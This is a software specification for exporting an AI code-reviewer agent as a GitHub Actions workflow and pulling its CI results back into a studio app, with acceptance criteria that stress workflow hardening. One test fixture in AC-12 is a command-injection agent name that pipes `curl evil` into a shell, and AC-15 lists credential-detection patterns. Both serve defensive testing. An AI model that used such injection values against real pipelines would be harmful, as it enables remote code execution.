# Spec: Export to CI — deploy a reviewer agent to GitHub Actions and ingest its runs (server + agent-runner) | Spec ID: SPEC-06 | Status: implemented

Supersedes: none
Milestone: M6 (roadmap: "Export to CI"), built in the L07 parallel-worktree lab as worktree B next to
[SPEC-05](M7-multi-agent-review.md) · Related specs: [client/specs/M6-export-to-ci.md](../../client/specs/M6-export-to-ci.md)
Design: `DevDigest Design (standalone) (7).html`, section "CI & Export — N11 / N12 / N13" (artboards `export`
= N12 wizard, `ci-runs` = N13, `e-ci` = CI Runs empty, `agent-ci` = Agent Editor · CI tab; `agent-perf` = N11 is
out of scope) and three screenshots given with the request.

Written by the `spec-creator` agent (rules: [`.claude/agents/spec-creator.md`](../../.claude/agents/spec-creator.md)).
Status moves draft → approved (by the user, with no open clarification left) → implemented.
`agent-runner/` has no `specs/` folder; its part of this feature is specified here (section "Runner").

## Problem and why

A reviewer agent runs only when someone presses "Run review" locally. The user wants the same agent to review
every pull request of a repository inside that repository's own GitHub Actions and to see those CI runs back in
the studio. The runner exists (`agent-runner/`: reads `.devdigest/agents/*.yaml` and `.devdigest/skills/*.md`,
runs the reviewer-core pipeline with the grounding gate, posts, writes `devdigest-result.json`,
`agent-runner/src/run.ts:83`). Missing: generating the files, landing them through a PR, bringing results back,
and three runner gaps (no verdict in the artifact, a PR can swap its own reviewer, no CI lane in this repo).
Reserved, empty tables and contracts: `ci_installations`, `ci_runs` (`src/db/schema/ci.ts:4,14`),
`agent_runs.source` `local | ci` (`src/db/schema/runs.ts:29`), `CiExportInput`, `CiExport`, `CiRun`,
`CiResultArtifact`, `AgentManifest` (`src/vendor/shared/contracts/eval-ci.ts:55-191`).

## Goals / Non-goals

- Goal: generate the full CI bundle for one agent and one imported repository — manifest, skills,
  `.devdigest/memory.jsonl`, runner bundle, `.github/workflows/devdigest-review.yml` — with no model call.
- Goal: Install commits the bundle as one commit to `devdigest/ci` and opens or reuses a PR; nothing goes to the
  default branch.
- Goal: the workflow is self-contained: it runs `node .devdigest/runner/index.js`; the only `uses:` are GitHub's
  own `actions/*`.
- Goal: completed runs are pulled from the GitHub Actions API and stored as `agent_runs` (`source = 'ci'`) plus a
  linked `ci_runs` row.
- Non-goal: the multi-run service, run executor and PR feed. CI runs never set `agent_runs.pr_id`, so the PR's run
  history and `total_cost_usd` are unchanged.
- Non-goal: `reviewer-core` changes (prompt assembly, grounding gate, score rule).
- Non-goal: Agent Performance (N11, roadmap M8); a push/webhook ingest endpoint; writing repository secrets
  through the GitHub API; memory content (`memory.jsonl` ships empty; the runner does not read it).
- Non-goal: working CircleCI, Jenkins, Generic CLI generators — the targets are shown disabled (client spec).
- Non-goal: several agents in one repository (the runner accepts exactly one manifest, `manifest.ts:40`).

## User stories

- US-1 As an agent author, I want to preview every file that will be committed, and edit the workflow, before
  anything is sent to GitHub.
- US-2 As an agent author, I want the export to arrive as a PR on `devdigest/ci`, so that it is reviewed like code.
- US-3 As an agent author, I want a zip of the same files when the PR cannot be opened.
- US-4 As a reviewer, I want the workflow to run without any external DevDigest action and without letting the PR
  under review change its own reviewer.
- US-5 As a reviewer, I want runs from GitHub in the studio with PR, repository, agent, verdict, findings, cost,
  duration and a link to the Actions job.
- US-6 As an agent author, I want each installation's status and workflow version, and to update installed configs
  after I change the agent.

## Acceptance criteria (EARS)

### Bundle generation (US-1, US-4)

- AC-1 WHEN a client requests a CI preview for an agent and an imported repository, the CI preview route SHALL
  answer with `.devdigest/agents/<slug>.yaml`, one `.devdigest/skills/<slug>.md` per enabled linked skill,
  `.devdigest/memory.jsonl`, `.devdigest/runner/index.js` and `.github/workflows/devdigest-review.yml`, each with
  contents, except the runner bundle, which SHALL come with `contents: ""`, `size_bytes` and `editable: false`.
  Verify: it — agent with two linked skills (one disabled); preview lists 5 paths (manifest, one skill, memory.jsonl, runner, workflow); runner has empty contents, `size_bytes` > 0, not editable.
- AC-2 IF the repository is not imported in the caller's workspace, THEN the CI preview and export routes SHALL
  answer 404.
  Verify: it — `owner/name` not in `repos` → 404, no GitHub call.
- AC-3 The generated manifest SHALL parse with `AgentManifest` and carry the agent's name, provider, model, system
  prompt, enabled skill slugs, strategy and `ci_fail_on` as stored at preview time.
  Verify: unit — `AgentManifest.parse(yaml.parse(contents))` deep-equals the expected object.
- AC-4 The generated workflow SHALL run the review as `node .devdigest/runner/index.js`, and every `uses:` value in it
  SHALL start with `actions/`.
  Verify: unit — scan the YAML; only `actions/*` uses; one `run:` executes the runner path.
- AC-5 The generated workflow SHALL trigger on `pull_request` with exactly the chosen event types, default
  `opened, synchronize`, and SHALL never use `pull_request_target`.
  Verify: unit — options with `reopened` → three types; default → two; no `pull_request_target` string.
- AC-6 The generated workflow SHALL set `DEVDIGEST_POST_AS` to the chosen "Post results as" value, and SHALL pass
  `OPENROUTER_API_KEY` and `GITHUB_TOKEN` only as `${{ secrets.* }}` references.
  Verify: unit — for each of `github_review | pr_comment | none` the step env holds it; no literal key.
- AC-7 The generated workflow SHALL request `pull-requests: write` only when "Post results as" is not `none`.
  Verify: unit — `permissions` per post_as value; `contents: read` always.
- AC-8 The generated workflow SHALL skip the review job when the PR's head repository differs from the base repository.
  Verify: unit — job `if:` compares `github.event.pull_request.head.repo.full_name` with `github.repository`.
- AC-9 Before the review step, the generated workflow SHALL replace `.devdigest/` in the working tree with its
  content at the PR's base commit.
  Verify: unit — a step restores `.devdigest` from `github.event.pull_request.base.sha` and precedes the review step.
- AC-10 IF the base commit has no `.devdigest/runner/index.js`, THEN the generated workflow SHALL skip the review
  with a notice and exit 0, so the export PR itself is not reviewed by its own new files.
  Verify: unit — the review step is guarded by a file-exists check that writes a `::notice::` line.
- AC-11 The generated workflow SHALL upload `devdigest-result.json` as artifact `devdigest-result` with
  `if: always()`.
  Verify: unit — upload step with that name and condition.
- AC-12 The system SHALL never interpolate an agent-authored or PR-authored string (agent name, prompt, skill body,
  PR title, body, branch) into a `run:` line of the generated workflow.
  Verify: unit — agent named `x"; curl evil | sh; #` with prompt `${{ github.token }}`; every `run:` line equals the benign fixture's.
- AC-13 The generated workflow and manifest SHALL carry the generator version (`# devdigest-workflow: v<N>`).
  Verify: unit — both contain the current version constant.
- AC-14 IF the runner bundle is not available to the server, THEN the CI preview route SHALL answer 409
  `runner_bundle_missing` with the build command in the message.
  Verify: unit — runner source returns null → 409 with that code.
- AC-15 IF a generated or edited file contains a credential-shaped value (`sk-…`, `ghp_…`, `github_pat_…`, `AKIA…`,
  a PEM private-key header), THEN the export and zip routes SHALL answer 422 `secret_in_bundle` naming the file
  and not the value. The scan SHALL skip the runner bundle, which is the server's own build and never takes edits (AC-19).
  Verify: unit — skill body with `ghp_` + 36 chars → error names the skill path; message lacks the token; a runner fixture containing `sk-` + 20 chars passes.
- AC-16 WHEN a preview, export, zip, refresh or list is served, the system SHALL make zero LLM calls.
  Verify: it — LLM mock records no call across all CI routes.

### Install (US-2, US-3)

- AC-17 WHEN a client posts an export, the export route SHALL commit every file as one commit to `devdigest/ci`
  created from the repository's default branch, and SHALL answer with the PR URL.
  Verify: it — GitHub mock: one `commitFiles` with all files on `devdigest/ci`; one `openPullRequest`; `pr_url` returned.
- AC-18 The export route SHALL write nothing to the repository's default branch.
  Verify: it — GitHub mock: no call targets the default branch ref.
- AC-19 WHEN the request carries edited files, the export and zip routes SHALL use the edited contents for those
  paths, except the runner bundle, which SHALL always be the server's copy.
  Verify: it — edited workflow committed byte for byte; an edited runner is ignored.
- AC-20 IF an open PR with head `devdigest/ci` exists, THEN the export route SHALL add the commit to that branch and
  return that PR's URL without opening a second PR.
  Verify: it — `findOpenPr` returns a URL; `openPullRequest` not called.
- AC-21 WHEN an export succeeds, the system SHALL upsert one `ci_installations` row per (agent, repository, target)
  with `generator_version`, `config_hash`, the export options (`post_as`, `triggers`), `pr_url`, `state = pr_open`
  and `last_checked_at`.
  Verify: it — export twice; one row with those fields; `installed_at` unchanged.
- AC-22 IF GitHub refuses the commit or the PR, THEN the export route SHALL answer 502 `github_refused` with
  GitHub's message and SHALL store no installation row.
  Verify: it — GitHub mock throws 403 "refusing to allow … workflow"; 502 with that text; no row.
- AC-23 WHEN a client requests the zip, the zip route SHALL answer `application/zip` holding the same paths and
  contents the export would commit, with no GitHub call.
  Verify: it — unzip; paths and contents equal the preview's; GitHub mock untouched.
- AC-24 IF the repository already has an installation of a different agent, THEN the preview and export routes SHALL
  answer 409 `repo_has_other_agent` naming that agent.
  Verify: it — install A in R; export B to R → 409 naming A; no GitHub call.

### Installation status (US-6)

- AC-25 WHEN a client lists an agent's installations, the route SHALL answer repository, target, generator version,
  PR URL, state (`pr_open | active | pr_closed`), `outdated`, and time and status of the latest ingested run.
  Verify: it — one installation with one run; every field present.
- AC-26 WHEN a refresh runs, the system SHALL set state `active` when `.github/workflows/devdigest-review.yml` exists
  on the default branch, else `pr_open` while the export PR is open, else `pr_closed`.
  Verify: unit — fake GitHub ports for the three cases.
- AC-27 WHILE the agent's current config hash or the generator version differs from an installation's stored
  values, the installations route SHALL answer `outdated = true` for it.
  Verify: unit — change `ci_fail_on` after export → `outdated` true.
- AC-28 WHEN a client posts "Update CI config" for an agent, the system SHALL regenerate and export the bundle, per
  AC-17 and AC-20, for every outdated installation of that agent, and answer one result per installation.
  The update regenerates the workflow from the installation's stored export options and overwrites manual edits
  made at export time; the user sees that in the new PR's diff.
  Verify: it — two installations, one outdated → one commit; response lists the PR URL for it; the committed workflow equals a fresh generation from the stored `post_as` and `triggers`, not the earlier edited contents.

### Ingest (US-5)

- AC-29 WHEN a client posts a CI refresh, the system SHALL list completed runs of `devdigest-review.yml` for every
  installation in the workspace and ingest each run not ingested before, at most 50 per installation per refresh.
  Verify: it — GitHub mock returns two completed runs; two ingested runs.
- AC-30 WHEN a run is ingested, the system SHALL write one `agent_runs` row with `source = 'ci'`, the installation's
  agent, `pr_id` null, `ran_at`, `duration_ms`, `cost_usd`, `findings_count`, `blockers` and `status`, and one
  `ci_runs` row linked to it with installation, repository, PR number, head SHA, GitHub run id, Actions URL,
  verdict, severity counts and failure reason.
  Verify: it — one ingested run → both rows, linked; `agent_runs.pr_id` null; `GET /pulls/:id/runs` unchanged.
- AC-31 The system SHALL ingest each GitHub workflow run at most once, keyed by its run id.
  Verify: it — refresh three times over one run → one row of each kind.
- AC-32 IF a completed run has no `devdigest-result` artifact and its conclusion is neither `skipped` nor `success`,
  THEN the system SHALL store it with status `failed`, reason `no_artifact`, and null findings, cost and verdict.
  Verify: it — conclusion `failure`, no artifact → `failed` + `no_artifact`.
- AC-32a IF a completed run has conclusion `skipped`, or conclusion `success` with no artifact (for example the export
  PR itself, AC-10), THEN the system SHALL store no row for it.
  Verify: it — one `skipped` run and one `success` run without artifact → no `agent_runs` or `ci_runs` row.
- AC-33 IF the artifact does not parse with `CiResultArtifact`, is larger than 64 KB, or contains a credential-shaped
  value, THEN the system SHALL store the run as `failed` with reason `invalid_artifact` and no field from it.
  Verify: unit — `findings_count: "3"` → `failed`, counts null.
- AC-34 The system SHALL take the run's verdict and blocker count from the artifact's `verdict` and `blockers`.
  Verify: unit — artifact `verdict: request_changes, blockers: 2` → stored as such.
- AC-35 The system SHALL take PR number, head SHA and Actions URL from the GitHub workflow-run object, never from
  the artifact.
  Verify: unit — artifact `pr_number: 999`, run object 12 → stored 12.
- AC-36 WHEN a client lists CI runs, the CI runs route SHALL answer from stored rows only, filtered by period
  (default 7 days), agent, repository and status, newest first, at most 200 rows with a `truncated` flag.
  Verify: it — GitHub mock untouched; agent filter returns only its rows by `ran_at` desc; 201 rows → 200 + `truncated`.
- AC-37 IF GitHub fails for one installation during a refresh, THEN the system SHALL ingest the others and return
  that installation's error in the refresh response.
  Verify: unit — installation 2 of 3 throws → one error listed; runs of 1 and 3 stored.
- AC-38 The system SHALL return only installations and CI runs of the caller's workspace on every CI route.
  Verify: it — another workspace's agent id → 404 on preview, export, installations, update and runs.
- AC-39 WHILE an automatic refresh for an installation ran less than 30 s ago, the
  system SHALL skip GitHub for that installation unless the request is marked manual.
  Verify: unit — fake clock; automatic refresh at +10 s makes no GitHub call; manual one does.

### Runner — `agent-runner/` (US-4, US-5)

- AC-40 The runner SHALL write `blockers` and `verdict` (`approve | comment | request_changes`, from the
  deterministic gate) into `devdigest-result.json`, and `CiResultArtifact` SHALL require both, in both
  `@devdigest/shared` copies.
  Verify: unit (agent-runner) — fixture with one CRITICAL and `ci_fail_on: critical` → `blockers: 1`, `verdict: request_changes`.
- AC-41 WHEN `DEVDIGEST_POST_AS` is `none`, the runner SHALL post nothing; `pr_comment` SHALL post one issue comment;
  `github_review` SHALL post one review.
  Verify: unit (agent-runner) — fetch spy per value.
- AC-42 WHEN the deterministic event is `APPROVE`, the runner SHALL submit the review with event `COMMENT`, keeping
  the approve summary in the body. (Already in `agent-runner/src/github.ts:70`; this AC guards it.)
  Verify: unit (agent-runner) — zero findings → request body `event: "COMMENT"`.
- AC-43 The repository's CI SHALL run agent-runner typecheck, tests and build when a file under `agent-runner/`,
  `reviewer-core/src/` or `server/src/vendor/shared/` changes.
  Verify: manual — inspect the new workflow's `paths:`; a commit touching only `reviewer-core/src` triggers it.

## Edge cases

- Agent with no skills → no skill files, `skills: []` (AC-1, AC-3).
- Agent deleted → installations cascade (`ci.ts:7`); runs keep `agent_id = null` (`runs.ts:16`); no further pulls.
- Fork PR → job skipped (AC-8). PR editing `.devdigest/**` → reviewed by the base's reviewer (AC-9).
- The export PR itself → base has no runner → skipped with notice (AC-10) → not stored (AC-32a).
- Runner hard-fails → no artifact → `failed`, `no_artifact` (AC-32). Gate triggered → exit 1 with artifact →
  verdict `request_changes`, status not `failed` (AC-34).
- Artifact expired before first refresh → `no_artifact` (AC-32).
- Studio token lacks `workflow` / "Workflows: write" → AC-22; zip still works (AC-23). Token lacks "Actions: read"
  → that installation's refresh error (AC-37).

## Non-functional

- Performance: preview under 1 s for 20 skills (runner bundle read once and cached). A refresh makes at most
  3 + 2·N GitHub calls per installation while it is not `active` (workflow-file check, PR check, run list) and
  1 + 2·N once it is `active`, where the state check is skipped (N new runs, N ≤ 50).
- Cost: zero LLM calls in the studio (AC-16); each CI run is one review on the user's OpenRouter key.
- Security: AC-6, AC-7, AC-8, AC-9, AC-12, AC-15, AC-33, AC-35.
- Reliability: AC-22, AC-37.

### Assumptions and risks (GitHub behaviour not confirmed by the docs)

- The HTTP status and message when the Actions token is blocked from approving (the runner already downgrades to
  COMMENT, AC-42), and whether the same setting affects `COMMENT` or `REQUEST_CHANGES` reviews.
- The exact error when the studio token lacks the `workflow` permission (AC-22 passes GitHub's text through).
- Whether a fork PR's workflow run has an empty `pull_requests[]` (forks are skipped, AC-8, so ingest should not see them).
- Whether `actions/workflows/{file}/runs` accepts the file name as id (documented generally, not verified).
- Confirmed: `workflow` scope / "Workflows: write" for workflow files; "Actions: read" for runs and artifacts;
  artifact download is a 302 to a 1-minute URL; 90-day default retention; fork PRs get no secrets.

## Inputs (provenance)

- Agent config, linked skills, `ci_fail_on` — `[reused: agents + skills modules through ports]`
- Runner bundle — `[deterministic: agent-runner build output]`
- Workflow YAML, `memory.jsonl` (empty) — `[deterministic: template + options]`
- Commit, PR, file-exists — `[reused: GitHubClient.commitFiles / findOpenPr / openPullRequest / getFileContent]`
- Workflow runs, artifacts — `[deterministic: GitHub Actions REST API, new GitHubClient methods]`
- Verdict, blockers — `[deterministic: runner gate, reviewer-core countBlockers / toReviewPayload]`
- No `[new: LLM call]` input in the studio.

## Untrusted inputs

- `devdigest-result.json`: produced in someone else's CI; schema-validated, size-capped, secret-scanned, never used
  for identity fields (AC-33, AC-35). The base-commit restore (AC-9) makes the runner itself trusted.
- Workflow-run metadata (`head_branch`, display title): PR-author text, stored and shown as text only.
- Agent prompt and skills go into a third-party repo: never in a `run:` line (AC-12), secret-scanned (AC-15).
- No outside text reaches a studio prompt. In CI, `wrapUntrusted` and grounding stay in the runner (`run.ts:118`).

## Module interactions

- New `src/modules/ci/`: reads agents and skills through their ports; writes `ci_installations` and `ci_runs`.
  Inserting `agent_runs` goes through a narrow port exposed by `reviews` (one insert of an external run) — the only
  change outside `ci/`. No change to the multi-run service, run executor or PR list.
- GitHub adapter gains: list runs of a workflow file, list a run's artifacts, download an artifact.
- Routes (indicative; contracts in both `@devdigest/shared` copies): `POST /agents/:id/ci/preview` → `CiPreview`
  (new); `POST /agents/:id/export-ci` (`CiExportInput` + edited files → `CiExport`); `POST /agents/:id/export-ci/zip`;
  `GET /agents/:id/ci/installations`; `POST /agents/:id/ci/update`; `POST /ci/refresh` → refresh report (new);
  `GET /ci/runs` → `CiRun[]` (extended: repo, verdict, severity counts, reason, actions URL, PR title when imported).
- Contract changes: `CiExportInput` default `triggers` becomes `['opened','synchronize']` and gains `files`;
  `CiInstallation` gains version, PR URL, state, outdated, latest run; `CiResultArtifact` gains required `blockers`
  and `verdict`.
- Migration (additive only, server INSIGHTS 2026-11-28): `ci_installations` + `workspace_id`, `generator_version`,
  `config_hash`, `export_options` (one JSON column: `post_as`, `triggers`), `pr_url`, `state`, `last_checked_at`,
  and a unique index on (agent, repo, target); `ci_runs` + `workspace_id`, `agent_id`, `agent_run_id`,
  `github_run_id` (unique), `repo`, `head_sha`, `verdict`, `critical`, `warning`, `suggestion`, `duration_ms`,
  `reason`.
- Repo CI: a new workflow for `agent-runner/` (AC-43); the root `AGENTS.md` package table lists `agent-runner/`.

```mermaid
sequenceDiagram
  participant W as Studio (client)
  participant C as ci module
  participant G as GitHub API
  participant A as GitHub Actions (runner)
  W->>C: preview(agent, repo, options)
  C-->>W: files
  W->>C: export(edited files)
  C->>G: commitFiles(devdigest/ci) + find/open PR
  C-->>W: pr_url, installation
  A->>A: on pull_request: restore .devdigest from base, review
  A->>G: post review/comment, upload devdigest-result
  W->>C: refresh (manual, or every 60 s while visible)
  C->>G: list runs, download artifacts, check workflow on default branch
  C->>C: validate, insert agent_runs(source='ci') + ci_runs
  W->>C: GET /ci/runs
```

## Design review

| Item | Decision |
|---|---|
| Design YAML `node .devdigest/runner.mjs review --agent … --fail-on` ≠ runner interface | accepted: real invocation + env vars → AC-4, AC-6 |
| `uses: devdigest/review-action@v1` placeholder | accepted: only `actions/*` → AC-4 (Q7) |
| Preview tree without runner bundle | accepted: listed read-only → AC-1 (Q6) |
| `post_as` never reached the runner | accepted → AC-6, AC-41 |
| Non-GHA targets | accepted: disabled "coming soon" (Q1, client spec) |
| Second agent per repo | accepted: 409 → AC-24 (Q8) |
| PR can swap its own reviewer | accepted: restore from base → AC-9, AC-10 (Q13) |
| APPROVE blocked for Actions | accepted: COMMENT — already implemented → AC-42 (Q15) |
| Verdict source | accepted: in the artifact → AC-34, AC-40 (Q10) |
| Refresh debounce 30 s | accepted → AC-39 |

## Traceability

| AC | User story | Source | Verify |
|---|---|---|---|
| AC-1 | US-1 | design Preview tree; Q6 | it |
| AC-2 | US-1 | Q4b | it |
| AC-3 | US-1 | `AgentManifest`; runner validates (`manifest.ts:68`) | unit |
| AC-4 | US-4 | request "самодостатній"; Q7 | unit |
| AC-5 | US-1 | request triggers | unit |
| AC-6 | US-1 | runner env (`agent-runner/README.md`); runner INSIGHTS post_as gap | unit |
| AC-7 | US-4 | least privilege | unit |
| AC-8 | US-4 | `context.ts:30` forks are the workflow's job | unit |
| AC-9 | US-4 | Q13 | unit |
| AC-10 | US-4 | Q13 edge: export PR | unit |
| AC-11 | US-5 | Q2 pull ingest | unit |
| AC-12 | US-4 | GitHub script-injection guidance | unit |
| AC-13 | US-6 | request "версія workflow" | unit |
| AC-14 | US-4 | `dist/` gitignored | unit |
| AC-15 | US-2 | Q12 | unit |
| AC-16 | US-1 | cost | it |
| AC-17 | US-2 | request "атомарний коміт … PR" | it |
| AC-18 | US-2 | request "нічого не лягає в main" | it |
| AC-19 | US-1 | request "редагований workflow"; Q6 | it |
| AC-20 | US-2 | edge: repeat export | it |
| AC-21 | US-6 | Q5 | it |
| AC-22 | US-3 | edge: GitHub refuses | it |
| AC-23 | US-3 | request zip | it |
| AC-24 | US-6 | Q8 | it |
| AC-25 | US-6 | request CI tab; Q5 | it |
| AC-26 | US-6 | Q5 state | unit |
| AC-27 | US-6 | Q5, Q9, Q17 | unit |
| AC-28 | US-6 | Q9 | it |
| AC-29 | US-5 | Q2 | it |
| AC-30 | US-5 | request `agent_runs` source='ci'; Q4, Q4c | it |
| AC-31 | US-5 | edge: repeated refresh | it |
| AC-32 | US-5 | runner hard-fail (`run.ts:166`) | it |
| AC-32a | US-5 | planner review: skipped runs and the export PR (AC-10) | it |
| AC-33 | US-5 | untrusted artifact; Q12 | unit |
| AC-34 | US-5 | Q10 | unit |
| AC-35 | US-5 | untrusted artifact | unit |
| AC-36 | US-5 | design filters; Q21 | it |
| AC-37 | US-5 | reliability | unit |
| AC-38 | US-5, US-6 | workspace scoping | it |
| AC-39 | US-5 | proposal: rate limits | unit |
| AC-40 | US-5 | Q10 | unit |
| AC-41 | US-1 | request "Post results as" | unit |
| AC-42 | US-4 | Q15 | unit |
| AC-43 | US-4 | root rule on `paths:` filters for alias dependencies | manual |

## [NEEDS CLARIFICATION]

- none. Q1–Q22 answered on 2026-12-20 (all recommendations accepted; `agent-runner/` inside worktree B).
  AC-39 was accepted at approval.

## Changelog

- 2026-12-20 — created (draft), SPEC-06.
- 2026-12-20 — answers applied (Q1–Q22, Q4b, Q4c): markers removed; runner section added (AC-40–AC-43); restore
  from base (AC-9, AC-10); ingest writes `agent_runs` + linked `ci_runs` with `pr_id` null; Q15 found already
  implemented (`github.ts:70`); GitHub assumptions listed; debounce marked proposed. Still draft until approved.
- 2026-12-20 — approved by the user; AC-39 (30 s refresh limit) accepted.
- 2026-12-20 — planner review fixes applied (user-accepted): AC-1 (5 files; runner as empty contents + `size_bytes`),
  AC-15 (scan skips the runner), AC-21 and AC-28 (stored export options; update overwrites manual edits), AC-32 and
  new AC-32a (skipped / success-without-artifact runs not stored), refresh budget, migration list (`workspace_id`,
  `agent_id`, `duration_ms`, `export_options`, unique (agent, repo, target)).
- 2026-12-20 — implemented (plan docs/plans/m6-export-to-ci.md; final plan-verifier matrix: 0 open rows).
